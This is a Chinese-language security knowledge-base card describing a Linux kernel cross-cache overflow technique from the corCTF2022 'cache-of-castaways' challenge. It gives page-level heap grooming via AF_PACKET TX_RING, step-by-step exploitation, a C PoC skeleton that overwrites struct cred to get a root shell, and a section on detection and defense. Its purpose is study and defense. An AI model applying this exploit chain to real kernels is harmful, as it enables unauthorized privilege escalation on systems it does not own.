---
id: binary-pwn-kernel-cross-cache-overflow-adjacent-page-cred
title: Cross-Cache Overflow：溢出越过 slab 页边界改写相邻 kmem_cache 的 cred 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: cross-cache-overflow-page-adjacent-cred-write
aliases:
- Cross-Cache Overflow
- cross-cache 溢出
- 跨缓存溢出
- 页级堆风水提权
- cache-of-castaways
- corCTF2022 castaways
- 相邻物理页跨 kmem_cache 越界写
tags:
- pwn
- kernel
- slub
- buddy
- cross-cache
- overflow
- cred
- lpe
- page-level
- heap-grooming
- packet-socket
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V738
  verified_at: '2026-11-14T07:52:23+08:00'
  notes: 已对照原文全文与 5 张图片核对：corCTF2022 cache-of-castaways 独立 kmem_cache(0x200, SLAB_ACCOUNT|SLAB_PANIC)、castaway_edit 从 object+6 memcpy 造成 6 字节越界、cred 192B/每页 21 个、PGV(TPACKET_V1+TX_RING) 页喷射与 unshare 绕过 CAP_NET_RAW、间隔释放风水（奇偶页分别给 cred/漏洞对象）、exp 常量 1000/514/400/0x200、payload usage=1+uid 低 16 位清零、提权后 uid=0 gid=1000 与截图一致。与 cross-cache UAF 卡（悬空指针别名）确为不同触发方式，dedup 边界成立；引用的页喷射/整页释放/pipe_buffer 卡均存在。原文未显式标记受影响版本（自定义 LKM），未 set-versions。未执行 PoC。
---

## 一句话结论

当漏洞对象位于独立的 `kmem_cache`、漏洞只能越界写几个字节时，先按页级堆风水把「漏洞对象所在 slab 页」与「`cred_jar` 的 slab 页」布置成物理相邻，再让对象末尾的 6 字节越界写跨过页边界落到 `struct cred` 开头，改写 `usage` 并清零 uid 的低 16 位；子进程 `getuid()==0` 后 `execve("/bin/sh")` 完成提权。全程不涉及 KASLR 泄露、ROP 或内核代码执行，是纯数据攻击。

## 原理

- **SLUB 建立在 buddy 之上**：`kmem_cache` 的 freelist 与 partial 链都为空（或缓存刚创建）时，SLUB 通过 `alloc_slab_page()` 向 buddy system 申请 `2^order` 个物理连续页，再切成固定大小 object。buddy 把高阶空闲块拆半分配，因此**来自不同 `kmem_cache` 的两张 slab 页天然可能物理相邻**。这就是 cross-cache overflow 的物理基础：页 A 里的漏洞对象溢出，越过页边界就落进页 B 的 victim cache 对象。
- **为什么不能同缓存内解决**：模块用 `SLAB_ACCOUNT|SLAB_PANIC` 创建了独立缓存（`kmem_cache_create("castaway_cache", 0x200, ...)`），在 `CONFIG_MEMCG_KMEM=y` 下不与通用 `kmalloc-cg-*` 混用；同时 SLUB 的 freelist next 指针存放位置随机，`CONFIG_SLAB_FREELIST_HARDENED` 还会对指针做编码校验，即使溢出一个 object 也构造不出合法 freelist，无法走「改 next 指针任意分配」的老路。于是唯一出路是**跨页溢出到另一个 cache**。
- **溢出模型**：对象 0x200 字节、8 个对象填满一张 4KB 页。模块的编辑函数先 `copy_from_user` 到内核栈，再 `memcpy(object + 6, src, size)`（`size ≤ 0x200`），因此最多写到 `object + 0x200 + 6`——正好越过页边界 6 字节，落在下一物理页的第 0~5 字节。由于拷贝发生在内核态到内核态，`CONFIG_HARDENED_USERCOPY` 检查不到这段越界。
- **为什么目标是 cred**：`struct cred` 以引用计数 `usage`（4 字节）开头，紧跟 `uid`。文章按「每页 21 个 cred」的 order-0 `cred_jar` 布局，把 6 字节 payload 设成 `usage=1` 且 `uid` 低 2 字节为 0：`usage=1` 保证 cred 不会被引用计数回收，清零低 16 位对小于 65536 的 uid（如 1000）等价于把 uid 改为 0。gid 不被触及，所以成功标志是 `uid=0` 而 `gid` 仍是原值。
- **页级堆风水（间隔释放法）**：buddy 遵循 LIFO/伙伴拆分规律，先大量申请单页耗尽低阶空闲页，再把页**隔一张释放一张**：空出的洞交给 `cred_jar`（clone 喷 cred），随后释放剩下的另一半，空出的洞交给漏洞 `kmem_cache`（分配漏洞对象）。这样两组 slab 页有较大概率落在同一高阶块的相邻半区，形成「cred 页 / 漏洞页」交错，溢出即命中 cred。
- **页分配原语**：用 `AF_PACKET` socket 的 `setsockopt(PACKET_TX_RING)` 经 `packet_set_ring() → alloc_pg_vec() → __get_free_pages(order)` 直接从 buddy 拿页（`tp_block_size=0x1000` 即 order-0），`close(fd)` 经 `free_pg_vec()` 整页归还，可按索引精确占位/释放（该方法源自 CVE-2017-7308 的利用）。`AF_PACKET/SOCK_RAW` 需要 `CAP_NET_RAW`，低权进程要 `unshare(CLONE_NEWUSER|CLONE_NEWNET)` 并写 `uid_map/gid_map` 获得该能力。
- **命名空间隔离的副作用**：做页喷射的进程必须在新 user/net namespace 中；但提权目标子进程必须留在**原 namespace**（否则在新 userns 里变成 uid 0 没有意义）。因此实现上把页喷射放到独立子进程，父进程通过管道下达 ALLOC/FREE 命令并回收结果，clone 出的提权子进程继续挂在原 namespace。
- **噪声控制**：`fork()` 会额外分配 `task_struct`、页表等大量无关结构，打乱页布局；改用 `clone(CLONE_FILES|CLONE_FS|CLONE_VM|CLONE_SIGHAND)` 最小化复制，把噪声压到可接受范围。子进程共享内存，用户态变量不可靠，检查提权是否成功的逻辑用只碰寄存器和系统调用的 naked 汇编实现，并用单独的管道唤醒。

## 触发条件

- 内核模块存在一个**独立 `kmem_cache`**（示例 `kmem_cache_create` 0x200 字节、`SLAB_ACCOUNT|SLAB_PANIC`），对象大小能整除页（如 512×8=4KB），且编辑/写入接口可在对象末尾产生跨页的少量越界写（示例 6 字节）。
- 目标内核的 `cred_jar` 为 order-0 slab（每页约 21 个 192 字节 cred），`struct cred` 开头为 `usage` + `uid`，布局与目标内核一致。
- 进程能创建 `AF_PACKET/SOCK_RAW` socket，或允许非特权 user namespace 与 net namespace（`CONFIG_PACKET` 开启）。
- 能大量 `clone` 子进程（每页 21 个 cred，示例喷 514 个）并让它们阻塞在管道上等待检查 uid。
- 允许概率性失败并重试：页级相邻依赖 buddy 分配顺序与内存碎片状态，参数（页数、间隔、clone 数）需按目标 slub order 与内存大小实测调整。

## 利用步骤

1. `sched_setaffinity` 绑定单核，打开漏洞设备；建立命令/回复管道并 `fork` 页喷射子进程。
2. 喷射子进程执行 `unshare(CLONE_NEWNS|CLONE_NEWUSER|CLONE_NEWNET)`，写 `/proc/self/setgroups` 为 deny、`uid_map/gid_map` 为 `0 <原uid> 1`，然后循环等待命令：ALLOC 时创建 `AF_PACKET` socket、`PACKET_VERSION=TPACKET_V1`、提交 `PACKET_TX_RING{tp_block_size=0x1000, tp_block_nr=1}`；FREE 时 `close` 对应 fd。
3. 父进程先分配约 1000 张单页，耗尽 buddy 低阶页，让后续分配趋于物理连续。
4. 释放奇数索引的页，留出空洞；随即 `clone(CLONE_FILES|CLONE_FS|CLONE_VM|CLONE_SIGHAND)` 喷约 514 个 cred，占住这些空洞；子进程在 naked 汇编里阻塞读 `check_root_pipe`。
5. 释放偶数索引的页，调用漏洞模块的分配接口创建约 400 个 0x200 对象（50 张 slab 页），让它们占住另一半空洞；对每个对象调用编辑接口，payload 在 `buf[0x200-6]` 处放 `usage=1`、其后两字节为 0，使 6 字节越界写落在相邻 cred 页的 `usage/uid` 上。
6. 父进程向 `check_root_pipe` 写入与子进程数量相同的字节释放所有子进程；每个子进程 `getuid()`，为 0 则 `execve("/bin/sh")`，否则 `nanosleep` 挂起。
7. 若未命中：重跑或调整页数/间隔/clone 数量；页级风水是概率性的。

## PoC

最小骨架（依据原文 exp 精简，原题参数：PGV_PAGE_NUM=1000、CRED_SPRAY_NUM=514、VUL_OBJ_NUM=400、VUL_OBJ_SIZE=0x200）：

```c
/* 1) 页喷射子进程：unshare 后按命令分配/释放 order-0 页 */
int create_socket_and_alloc_pages(unsigned int size, unsigned int nr) {
    int fd = socket(AF_PACKET, SOCK_RAW, PF_PACKET);
    int version = TPACKET_V1;
    struct tpacket_req req = {0};
    setsockopt(fd, SOL_PACKET, PACKET_VERSION, &version, sizeof(version));
    req.tp_block_size = size;   /* 0x1000 -> order-0 单页 */
    req.tp_block_nr = nr;
    req.tp_frame_size = 0x1000;
    req.tp_frame_nr = size * nr / 0x1000;
    if (setsockopt(fd, SOL_PACKET, PACKET_TX_RING, &req, sizeof(req)) < 0) {
        close(fd); return -1;
    }
    return fd;                  /* close 即整页归还 buddy */
}

/* 2) 漏洞对象 6 字节越界 payload：usage=1，uid 低 2 字节清零 */
void trigger(int dev_fd, int i) {
    char buf[0x200];
    memset(buf, 0, sizeof(buf));
    *(uint32_t *)&buf[0x200 - 6] = 1;   /* 落在 cred->usage，之后 2 字节落在 uid */
    struct { int64_t index; size_t size; void *buf; } r = {i, 0x200, buf};
    ioctl(dev_fd, 0xCAFEBABE);          /* alloc 一个漏洞对象 */
    ioctl(dev_fd, 0xF00DBABE, &r);      /* edit：memcpy(object+6, buf, 0x200) */
}

/* 3) 父进程主流程 */
int main(void) {
    bind_cpu(0);
    int dev_fd = open("/dev/castaway", O_RDWR);
    /* pipe(cmd_pipe_req)/pipe(cmd_pipe_reply)/pipe(check_root_pipe)；
       fork 后子进程跑 unshare_setup() + spray_cmd_handler() */
    for (int i = 0; i < 1000; i++) alloc_page(i);          /* 耗尽低阶页 */
    for (int i = 1; i < 1000; i += 2) free_page(i);        /* 留奇数空洞给 cred */
    for (int i = 0; i < 514; i++)
        simple_clone(CLONE_FILES|CLONE_FS|CLONE_VM|CLONE_SIGHAND, waiting_for_root_fn);
    for (int i = 0; i < 1000; i += 2) free_page(i);        /* 留偶数空洞给漏洞对象 */
    for (int i = 0; i < 400; i++) trigger(dev_fd, i);
    write(check_root_pipe[1], "x", 514);                   /* 放行子进程 */
}

/* 4) 子进程（naked 汇编，避免使用共享内存/栈）：
   read(check_root_pipe[0], buf, 1); getuid(); if (uid==0) execve("/bin/sh"); else nanosleep */
```

具体 alloc_page/free_page、unshare_setup、simple_clone 与 waiting_for_root_fn 的实现见原文；不同内核的 cred 布局、`objs_per_slab` 与 buddy 行为不同，页数和间隔比例必须按目标环境重算，不要照抄常量。

## 变体与关联

- **页喷射原语**：`PF_PACKET TX_RING` 的分配/释放细节与其在其它页级利用中的用法见 [[binary-pwn-kernel-buddy-page-spray-packet-tx-ring]]；本卡只把该原语当作页级风水的编排手段。
- **与 Cross-Cache UAF 的区别**：[[binary-pwn-kernel-cross-cache-uaf-cred-jar-clone-lpe]] 是先把漏洞对象全部释放、让整页归还 buddy，再由 cred_jar 取回同一物理页，让**悬空指针别名**到 cred；本卡**不释放任何对象**，靠物理相邻页的**越界写**命中 cred。前者需要 UAF 读写原语，后者只需要一个小溢出，但后者要求精确控制相邻关系。
- **SLUB 整页释放的精确布点**：见 [[binary-pwn-kernel-slub-cpu-partial-stepwise-page-release-cross-cache]]；若漏洞模型是释放而非溢出，应改用该卡的七步法。
- **其它 victim 选择**：越界字节数更多时，可改为覆写 `pipe_buffer`（见 [[binary-pwn-kernel-page-level-uaf-pipe-buffer-off-by-null]]）、`msg_msg`、`sk_buff`、页表等；6 字节溢出因长度受限，cred 开头是最自然的目标。
- **页喷射 API 变体**：`PACKET_RX_RING` 同样走 `alloc_pg_vec()`；`mmap` 会产生页表等大量噪声，`fcntl(F_SETPIPE_SZ)` 走 slub 而非直接向 buddy 要页，均不如 TX_RING 适合已知页布局。
- **边界**：需要目标允许非特权 user/net namespace 或已有 `CAP_NET_RAW`；`cred` 布局变化、`objs_per_slab` 不同、内存碎片严重时命中率显著下降；本卡内容来自 CTF 题（corCTF2022 cache-of-castaways），实际内核需重新核对偏移与 slub 参数。

## 检测与防御

- **修复根因**：编辑接口对 `copy_from_user` 的长度与目标偏移做严格校验，禁止 `object + 偏移 + size` 越过对象边界；`memcpy(dst+6, src, 0x200)` 这类「起始偏移 + 全尺寸」组合本身就是 bug。
- **缓解局限**：`CONFIG_SLAB_FREELIST_HARDENED/RANDOM`、`SLAB_ACCOUNT` 的缓存隔离只阻断同缓存 freelist 攻击，**不能阻止物理相邻页的跨缓存溢出**；`CONFIG_HARDENED_USERCOPY` 也检查不到内核到内核的越界拷贝。KASAN/KFENCE 能在测试环境暴露越界，但不能作为运行时防线。
- **攻击面收敛**：关闭非特权 user namespace，收紧 `CAP_NET_RAW`；容器 seccomp 阻断 `socket(AF_PACKET, SOCK_RAW, ...)`、`setsockopt(PACKET_TX_RING)` 与 `unshare(CLONE_NEWUSER|CLONE_NEWNET)`，可同时废掉页喷射能力。
- **检测**：短时间大量 `clone` 且子进程阻塞在管道、进程 uid 从非零突变为 0 但无 `setuid` 调用、同一进程反复创建/关闭大 `TPACKET` ring，均属可疑；用 LSM/eBPF 监控 `cred` 字段变化与 `AF_PACKET` 页分配规模。
- **资源限制**：限制进程/线程数与 packet ring 的最大块数/块大小，降低可喷射页规模，但只能提高利用成本，不能根治越界写。
